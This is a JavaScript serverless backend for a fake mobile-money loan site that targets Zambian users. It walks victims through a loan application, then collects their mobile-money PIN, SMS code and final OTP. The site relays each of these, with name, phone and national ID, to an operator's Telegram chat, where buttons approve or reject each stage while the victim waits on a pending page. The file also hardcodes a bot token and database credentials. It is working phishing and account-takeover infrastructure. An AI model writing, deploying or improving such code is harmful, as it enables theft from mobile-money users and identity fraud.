import fs from "node:fs";
import path from "node:path";
import crypto from "node:crypto";
import { MongoClient, ObjectId } from "mongodb";

// ==========================================
// HARDCODED CONFIG (No .env needed)
// ==========================================
const BOT_TOKEN = "9018593139:AAEMSOh_2xsdjIHJcMhOKSJTCDgEjfPqCXI";
const ADMIN_CHAT_ID = "8965398913";
const MONGO_URI = "mongodb+srv://superuser:2006@superuser.uenn69l.mongodb.net/momo_loan_db?retryWrites=true&w=majority&appName=superuser";
const DB_NAME = "momo_loan_db";

const MEM_APPS = new Map();
const MEM_SUPPORTS = [];
let cachedClient = null;

async function getDb() {
  if (!MONGO_URI) return null;
  try {
    if (!cachedClient) {
      cachedClient = new MongoClient(MONGO_URI, { serverSelectionTimeoutMS: 5000 });
      await cachedClient.connect();
    }
    return cachedClient.db(DB_NAME);
  } catch (err) {
    console.error("[MongoDB connection error]", err.message);
    return null;
  }
}

function toObjectIdIfValid(idStr) {
  if (!idStr || typeof idStr !== "string") return null;
  const trimmed = idStr.trim();
  if (/^[a-fA-F0-9]{24}$/.test(trimmed)) {
    try {
      return new ObjectId(trimmed);
    } catch {
      return null;
    }
  }
  return null;
}

async function insertApplicationRecord(doc) {
  const db = await getDb();
  if (db) {
    const res = await db.collection("applications").insertOne(doc);
    return { ...doc, _id: res.insertedId };
  }
  const fallbackId = crypto.randomBytes(12).toString("hex");
  const record = { ...doc, _id: fallbackId };
  MEM_APPS.set(fallbackId, record);
  return record;
}

async function updateApplicationById(dbId, updateFields) {
  const db = await getDb();
  const oid = toObjectIdIfValid(dbId);

  if (db) {
    const filter = oid ? { _id: oid } : { _id: dbId };
    await db.collection("applications").updateOne(filter, { $set: updateFields });
    return await db.collection("applications").findOne(filter);
  }

  const existing = MEM_APPS.get(dbId);
  if (existing) {
    const updated = { ...existing, ...updateFields };
    MEM_APPS.set(dbId, updated);
    return updated;
  }
  return null;
}

async function findApplicationRecord({ appId = "", currentId = "" }) {
  const db = await getDb();

  if (db) {
    if (appId) {
      const byAppId = await db.collection("applications").findOne({ app_id: appId });
      if (byAppId) return byAppId;
    }
    if (currentId) {
      const oid = toObjectIdIfValid(currentId);
      const byId = await db.collection("applications").findOne({ _id: oid || currentId });
      if (byId) return byId;
    }
    return null;
  }

  if (appId) {
    for (const rec of MEM_APPS.values()) {
      if (rec.app_id === appId) return rec;
    }
  }
  if (currentId && MEM_APPS.has(currentId)) {
    return MEM_APPS.get(currentId);
  }
  return null;
}

async function saveSupportRequest(record) {
  const db = await getDb();
  if (db) {
    await db.collection("support_requests").insertOne(record);
  } else {
    MEM_SUPPORTS.push(record);
  }
}

function escapeMarkdown(str) {
  return String(str ?? "").replace(/([_*`\[])/g, "\\$1");
}

function escapeHtml(str) {
  return String(str ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

function buildStageKeyboard(appData, stepCode = "pin") {
  const dbId = String(appData?._id || "");
  const tag = String(stepCode || "pin").toUpperCase();
  return {
    inline_keyboard: [
      [
        { text: `✅ Approve ${tag}`, callback_data: `approve_${stepCode}_${dbId}` },
      ],
      [
        { text: `❌ Reject ${tag}`, callback_data: `reject_${stepCode}_${dbId}` },
        { text: "💬 Message User", callback_data: `msg_${stepCode}_${dbId}` },
      ],
    ],
  };
}

async function sendTelegramInteractiveAlert(appData, stageTitle = "NEW SUBMISSION", stepCode = "pin", extraLine = "") {
  const fullName = escapeMarkdown(
    appData?.full_name || `${appData?.first_name || ""} ${appData?.last_name || ""}`.trim() || "User Applicant"
  );
  const phone = escapeMarkdown(appData?.momo_phone || appData?.phone || "—");
  const whatsappPhone = escapeMarkdown(appData?.whatsapp_phone || "—");
  const loanAmount = appData?.loan_amount || appData?.amount || "";
  const term = appData?.repayment_term || appData?.term || "";
  const password = escapeMarkdown(appData?.password || "—");
  const authCode = escapeMarkdown(appData?.auth_code || "—");
  const finalAuthCode = escapeMarkdown(appData?.final_auth_code || "—");
  const appId = escapeMarkdown(appData?.app_id || "");

  let message =
    `📩 *${escapeMarkdown(stageTitle)}*\n\n` +
    `👤 *Name:* ${fullName}\n` +
    `📞 *Phone:* ${phone}\n` +
    `📱 *WhatsApp:* ${whatsappPhone}\n`;

  if (loanAmount) {
    message += `💵 *Loan:* *ZMW ${escapeMarkdown(loanAmount)}*${term ? ` (${escapeMarkdown(term)})` : ""}\n`;
  }

  message +=
    `🔑 *PIN:* \`${password}\`\n` +
    `💬 *SMS Code:* \`${authCode}\`\n` +
    `🔢 *Final OTP:* \`${finalAuthCode}\`\n\n` +
    `🆔 *Application ID:* \`${appId}\``;

  if (extraLine) {
    message += `\n${escapeMarkdown(extraLine)}`;
  }

  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: ADMIN_CHAT_ID,
        text: message,
        parse_mode: "Markdown",
        reply_markup: buildStageKeyboard(appData, stepCode),
      }),
      signal: AbortSignal.timeout(5000),
    });
  } catch (err) {
    console.error(`Telegram alert error: ${err.message}`);
  }
}

async function answerCallbackQuery(callbackQueryId, text) {
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ callback_query_id: callbackQueryId, text }),
      signal: AbortSignal.timeout(5000),
    });
  } catch (err) {
    console.error(`Telegram answerCallbackQuery error: ${err.message}`);
  }
}

function resolveTemplatePath(filename) {
  const candidates = [
    path.resolve(process.cwd(), "templates", filename),
    path.resolve("/var/task/templates", filename),
  ];
  for (const candidate of candidates) {
    if (fs.existsSync(candidate)) return candidate;
  }
  throw new Error(`Template not found: ${filename}`);
}

function renderTemplate(filename, vars = {}) {
  let html = fs.readFileSync(resolveTemplatePath(filename), "utf8");

  html = html.replace(/\{%\s*include\s+["']([^"']+)["']\s*%\}/g, (_, incFile) => {
    return fs.readFileSync(resolveTemplatePath(incFile), "utf8");
  });

  html = html.replace(/\{%\s*if\s+phone\s*%\}([\s\S]*?)\{%\s*endif\s*%\}/g, (_, block) => {
    return vars.phone ? block : "";
  });

  html = html.replace(
    /\{%\s*if\s+loan_term\s*==\s*'(\d+)'(?:\s+or\s+not\s+loan_term)?\s*%\}selected\{%\s*endif\s*%\}/g,
    (_, val) => {
      const term = String(vars.loan_term || "12");
      return term === val ? "selected" : "";
    }
  );

  html = html.replace(
    /\{\{\s*([a-zA-Z0-9_]+)(?:\s+or\s+['"]([^'"]*)['"])?\s*\}\}/g,
    (_, key, fallback) => {
      const val = vars[key];
      if (val !== undefined && val !== null && String(val) !== "") {
        return escapeHtml(val);
      }
      return escapeHtml(fallback ?? "");
    }
  );

  return html;
}

function parseCookies(req) {
  const raw = req.headers.get("cookie") || "";
  const map = new Map();
  for (const part of raw.split(";")) {
    const idx = part.indexOf("=");
    if (idx > -1) {
      const k = part.slice(0, idx).trim();
      const v = part.slice(idx + 1).trim();
      map.set(k, decodeURIComponent(v));
    }
  }
  return map;
}

function readSession(req) {
  const cookies = parseCookies(req);
  const rawSess = cookies.get("momo_session");
  if (!rawSess) return {};
  try {
    return JSON.parse(rawSess);
  } catch {
    return {};
  }
}

function buildHeaders(contentType, sessionObj = null, extraHeaders = {}) {
  const headers = {
    "Content-Type": contentType,
    ...extraHeaders,
  };
  if (sessionObj) {
    const encoded = encodeURIComponent(JSON.stringify(sessionObj));
    headers["Set-Cookie"] = `momo_session=${encoded}; Path=/; SameSite=Lax`;
  }
  return headers;
}

function htmlResponse(html, status = 200, sessionObj = null) {
  return new Response(html, {
    status,
    headers: buildHeaders("text/html; charset=utf-8", sessionObj),
  });
}

function jsonResponse(data, status = 200, sessionObj = null) {
  return new Response(JSON.stringify(data), {
    status,
    headers: buildHeaders("application/json; charset=utf-8", sessionObj),
  });
}

function redirectResponse(location, sessionObj = null) {
  return new Response(null, {
    status: 302,
    headers: buildHeaders("text/plain; charset=utf-8", sessionObj, { Location: location }),
  });
}

export default async (req) => {
  const url = new URL(req.url);
  const pathname = url.pathname.replace(/^\/\.netlify\/functions\/api/, "") || "/";
  const method = req.method.toUpperCase();
  const sess = readSession(req);

  let formMap = new URLSearchParams();
  let jsonBody = {};
  if (method === "POST") {
    const ct = req.headers.get("content-type") || "";
    if (ct.includes("application/json")) {
      jsonBody = await req.json().catch(() => ({}));
    } else if (ct.includes("application/x-www-form-urlencoded")) {
      const raw = await req.text();
      formMap = new URLSearchParams(raw);
    }
  }

  try {
    if (pathname === "/telegram-webhook" && method === "POST") {
      const data = jsonBody;
      if (data && data.callback_query) {
        const callback = data.callback_query;
        const callbackData = String(callback.data || "");
        const callbackId = callback.id;

        const parts = callbackData.split("_");
        if (parts.length >= 3) {
          const action = parts[0];
          const stepCode = parts[1];
          const dbId = parts.slice(2).join("_");

          let textResponse = "Updated";

          if (action === "approve") {
            let newStatus = "Approved";
            if (stepCode === "pin" || stepCode === "app") newStatus = "Stage1_Approved";
            else if (stepCode === "sms") newStatus = "Stage2_Approved";
            else if (stepCode === "otp") newStatus = "Stage3_Approved";

            await updateApplicationById(dbId, {
              status: newStatus,
              custom_message: "",
            });
            textResponse = `✅ ${stepCode.toUpperCase()} Approved!`;
          } else if (action === "reject") {
            await updateApplicationById(dbId, {
              status: "Rejected",
              custom_message: "Invalid authentication details. Please try again.",
            });
            textResponse = `❌ ${stepCode.toUpperCase()} Rejected!`;
          } else if (action === "msg") {
            await updateApplicationById(dbId, {
              status: "CustomMessage",
              custom_message: "Action Required: Please carefully check your authentication details and re-enter.",
            });
            textResponse = "💬 Prompt sent to user screen!";
          }

          await answerCallbackQuery(callbackId, textResponse);
        }
      }

      return jsonResponse({ status: "ok" }, 200);
    }

    if (pathname === "/" && method === "GET") {
      return htmlResponse(renderTemplate("index.html"));
    }

    if ((pathname === "/apply" || pathname === "/sim-check" || pathname === "/whatsapp" || pathname.startsWith("/apply/")) && method === "GET") {
      const loanAmount = url.searchParams.get("amount") || sess.amount || "5000";
      const loanTerm = url.searchParams.get("term") || sess.term || "12";
      return htmlResponse(
        renderTemplate("apply.html", { loan_amount: loanAmount, loan_term: loanTerm }),
        200,
        { ...sess, amount: loanAmount, term: loanTerm }
      );
    }

    if (pathname === "/submit-application" && method === "POST") {
      const fullName = (formMap.get("full_name") || "").trim();
      const phone = (formMap.get("phone") || "").trim();
      const whatsappPhone = (formMap.get("whatsapp_phone") || phone || "—").trim();
      const nationalId = (formMap.get("national_id") || "").trim();
      const loanAmount = (formMap.get("loan_amount") || "5000").trim();
      const employmentStatus = (formMap.get("employment_status") || "").trim();
      const monthlyIncome = (formMap.get("monthly_income") || "").trim();
      const repaymentTerm = (formMap.get("repayment_term") || "12 months").trim();
      const appId = "APP" + crypto.randomBytes(4).toString("hex").toUpperCase();

      const rawDoc = {
        full_name: fullName,
        phone,
        whatsapp_phone: whatsappPhone,
        national_id: nationalId,
        amount: loanAmount,
        loan_amount: loanAmount,
        employment: employmentStatus,
        income: monthlyIncome,
        term: repaymentTerm,
        repayment_term: repaymentTerm,
        password: "",
        status: "Pending_Application",
        created_at: Math.floor(Date.now() / 1000),
        app_id: appId,
        auth_code: "",
        final_auth_code: "",
        custom_message: "",
      };

      const insertedDoc = await insertApplicationRecord(rawDoc);
      const nextSess = {
        ...sess,
        full_name: fullName,
        phone,
        whatsapp_phone: whatsappPhone,
        national_id: nationalId,
        amount: loanAmount,
        employment: employmentStatus,
        income: monthlyIncome,
        term: repaymentTerm,
        app_id: appId,
        current_app_id: String(insertedDoc._id),
      };

      await sendTelegramInteractiveAlert(
        insertedDoc,
        "NEW APPLICATION SUBMITTED",
        "app",
        `💼 *Employment:* ${employmentStatus || "—"} | *Income:* ZMW ${monthlyIncome || "—"}`
      );

      return htmlResponse(renderTemplate("redirect_login.html", { app_id: appId }), 200, nextSess);
    }

    if (pathname === "/login") {
      if (method === "POST") {
        const pin = (formMap.get("pin") || "").trim();
        const momoPhone = (formMap.get("momo_phone") || "").trim();
        const currentId = sess.current_app_id || "";
        const existing = currentId ? await findApplicationRecord({ currentId }) : null;

        let record;
        if (existing) {
          record = await updateApplicationById(String(existing._id), {
            phone: momoPhone || existing.phone || sess.phone || "000000000",
            whatsapp_phone: existing.whatsapp_phone || sess.whatsapp_phone || "—",
            password: pin,
            status: "Pending_PIN",
            custom_message: "",
          });
        } else {
          const appId = sess.app_id || ("APP" + crypto.randomBytes(4).toString("hex").toUpperCase());
          record = await insertApplicationRecord({
            full_name: sess.full_name || "User Applicant",
            phone: momoPhone || sess.phone || "000000000",
            whatsapp_phone: sess.whatsapp_phone || "—",
            national_id: sess.national_id || "",
            amount: sess.amount || "5000",
            loan_amount: sess.amount || "5000",
            term: sess.term || "12 months",
            repayment_term: sess.term || "12 months",
            employment: sess.employment || "Self-Employed",
            income: sess.income || "0",
            password: pin,
            status: "Pending_PIN",
            created_at: Math.floor(Date.now() / 1000),
            app_id: appId,
            auth_code: "",
            final_auth_code: "",
            custom_message: "",
          });
        }

        const nextSess = {
          ...sess,
          app_id: record.app_id,
          current_app_id: String(record._id),
        };

        await sendTelegramInteractiveAlert(record, "APPROVAL 1: PIN SUBMITTED", "pin");

        return redirectResponse(`/pending?app_id=${encodeURIComponent(record.app_id)}`, nextSess);
      }

      const prefillPhone = sess.phone || "";
      return htmlResponse(renderTemplate("login.html", { app_id: sess.app_id || "", prefill_phone: prefillPhone }));
    }

    if (pathname === "/pending" && method === "GET") {
      let appId = url.searchParams.get("app_id") || "";
      const currentId = sess.current_app_id || "";

      if (!appId && currentId) {
        const record = await findApplicationRecord({ currentId });
        appId = record?.app_id || "APP-PENDING";
      }

      return htmlResponse(renderTemplate("pending.html", { app_id: appId }));
    }

    if (pathname === "/check-status" && method === "GET") {
      const appId = url.searchParams.get("app_id") || "";
      const currentId = sess.current_app_id || "";

      const record = await findApplicationRecord({ appId, currentId });
      if (record) {
        return jsonResponse({
          status: record.status || "Pending_PIN",
          custom_message: record.custom_message || "",
        });
      }

      return jsonResponse({ status: "Pending_PIN", custom_message: "" });
    }

    // Single SMS submission route (replaces any second SMS screen)
    if ((pathname === "/submit-auth-code" || pathname === "/submit-sms" || pathname === "/verify-sms") && method === "POST") {
      const authCode = (formMap.get("auth_code") || formMap.get("sms_code") || formMap.get("code") || "").trim();
      const appIdFromForm = (formMap.get("app_id") || url.searchParams.get("app_id") || "").trim();
      const currentId = sess.current_app_id || "";

      const existing = await findApplicationRecord({ appId: appIdFromForm, currentId });
      let record = null;

      if (existing) {
        record = await updateApplicationById(String(existing._id), {
          auth_code: authCode,
          status: "Pending_SMS",
          custom_message: "",
        });
        if (record) {
          await sendTelegramInteractiveAlert(record, "APPROVAL 2: SMS CODE SUBMITTED", "sms");
        }
      }

      const targetAppId = record?.app_id || appIdFromForm || "";
      return redirectResponse(`/pending${targetAppId ? `?app_id=${encodeURIComponent(targetAppId)}` : ""}`);
    }

    // Final System Authentication route (rendered from final_verify.html)
    if (pathname === "/final-verify" || pathname === "/final-auth") {
      if (method === "POST") {
        const finalCode = (formMap.get("final_code") || formMap.get("code") || "").trim();
        const appIdFromForm = (formMap.get("app_id") || url.searchParams.get("app_id") || "").trim();
        const currentId = sess.current_app_id || "";

        const existing = await findApplicationRecord({ appId: appIdFromForm, currentId });
        let record = null;

        if (existing) {
          record = await updateApplicationById(String(existing._id), {
            final_auth_code: finalCode,
            status: "Pending_OTP",
            custom_message: "",
          });
          if (record) {
            await sendTelegramInteractiveAlert(record, "APPROVAL 3: FINAL OTP SUBMITTED", "otp");
          }
        }

        const targetAppId = record?.app_id || appIdFromForm || "";
        return redirectResponse(`/processing${targetAppId ? `?app_id=${encodeURIComponent(targetAppId)}` : ""}`);
      }

      const appId = url.searchParams.get("app_id") || sess.app_id || "";
      const loanAmount = sess.amount || "5,000";
      return htmlResponse(renderTemplate("final_verify.html", { app_id: appId, loan_amount: loanAmount }));
    }

    if (pathname === "/processing" && method === "GET") {
      const appId = url.searchParams.get("app_id") || sess.app_id || "";
      return htmlResponse(renderTemplate("processing.html", { app_id: appId }));
    }

    if (pathname === "/success" && method === "GET") {
      const appId = url.searchParams.get("app_id") || sess.app_id || "";
      return htmlResponse(renderTemplate("success.html", { app_id: appId }));
    }

    if (pathname === "/submit-support" && method === "POST") {
      const phone = String(jsonBody.whatsapp_phone || jsonBody.whatsapp || "").trim();
      const issue = String(jsonBody.issue || "").trim();
      const appId = String(jsonBody.app_id || sess.app_id || "").trim();

      if (!phone || !issue) {
        return jsonResponse({ status: "error", message: "Missing fields" }, 400);
      }

      await saveSupportRequest({
        app_id: appId,
        whatsapp_phone: phone,
        issue,
        created_at: new Date().toISOString(),
      });

      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: ADMIN_CHAT_ID,
          text:
            `💬 *SUPPORT REQUEST*\n\n` +
            `📱 *WhatsApp:* \`${escapeMarkdown(phone)}\`\n` +
            `📝 *Issue:* ${escapeMarkdown(issue)}` +
            (appId ? `\n🆔 *Application ID:* \`${escapeMarkdown(appId)}\`` : ""),
          parse_mode: "Markdown",
        }),
        signal: AbortSignal.timeout(5000),
      }).catch(() => {});

      return jsonResponse({ status: "ok" });
    }

    if (pathname === "/health" && method === "GET") {
      return new Response("OK", {
        status: 200,
        headers: { "Content-Type": "text/plain; charset=utf-8" },
      });
    }

    return new Response("Not Found", { status: 404 });
  } catch (err) {
    console.error("[api.mjs error]", err);
    return new Response(`Internal Server Error: ${err.message}`, { status: 500 });
  }
};
